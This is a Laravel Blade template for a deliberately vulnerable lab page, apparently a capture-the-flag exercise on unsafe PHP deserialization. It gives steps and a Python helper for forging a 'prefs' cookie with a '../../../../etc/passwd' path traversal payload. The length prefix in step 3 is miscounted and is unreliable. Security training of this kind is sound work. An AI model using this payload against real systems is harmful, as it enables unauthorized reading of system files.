@extends('layouts.app')
@section('title', 'Deserialization — A08')
@section('content')
<div class="container py-4">
    <div class="row justify-content-center">
        <div class="col-md-8">
            <h4 class="fw-bold mb-2"><i class="bi bi-shield-slash me-2 text-dark"></i>A08 — Deserialization Lab</h4>
            <div class="alert alert-danger small">
                <strong>⚠ Deliberately Vulnerable:</strong> Your theme preference is stored as a PHP serialized object
                in the <code>prefs</code> cookie. Modify it to inject a path traversal in the <code>theme</code> property.
            </div>

            @if($exploited)
            <div class="alert alert-success">
                <strong>Exploit Detected!</strong> Path traversal attempt detected in deserialized cookie.<br>
                <strong>Flag:</strong> <code>{{ $flag }}</code>
            </div>
            @endif

            <div class="card border-0 shadow-sm mb-4">
                <div class="card-header fw-bold small">User Preferences</div>
                <div class="card-body">
                    <p class="small text-muted">Current theme: <code>{{ $theme }}</code></p>
                    <div class="alert alert-secondary small">
                        <strong>Current prefs cookie (base64-decoded):</strong><br>
                        @if($prefsCookie)
                        <code>{{ base64_decode($prefsCookie) }}</code>
                        @else
                        <em>No prefs cookie set yet — reload the page.</em>
                        @endif
                    </div>
                    <div class="mt-3 small">
                        <strong>How to exploit:</strong>
                        <ol>
                            <li>Decode the <code>prefs</code> cookie from base64</li>
                            <li>Modify the <code>theme</code> property to <code>../../../../etc/passwd</code></li>
                            <li>Update the string length prefix: <code>s:20:"../../../../etc/passwd"</code> → <code>s:23:"../../../../etc/passwd"</code></li>
                            <li>Re-base64-encode and set the cookie</li>
                            <li>Reload this page</li>
                        </ol>
                        <strong>Python helper:</strong>
                        <div class="code-block mt-2">
<pre>import base64, re
cookie = "{{ $prefsCookie }}"
decoded = base64.b64decode(cookie).decode()
payload = '../../../../etc/passwd'
new = re.sub(r's:\d+:"[^"]*"', f's:{len(payload)}:"{payload}"', decoded, count=1)
print(base64.b64encode(new.encode()).decode())</pre>
                        </div>
                    </div>
                </div>
            </div>

            <a href="{{ route('challenges.show', 'a08-unsafe-deserialization') }}" class="btn btn-sm btn-outline-secondary">← Back to Challenge</a>
        </div>
    </div>
</div>
@endsection
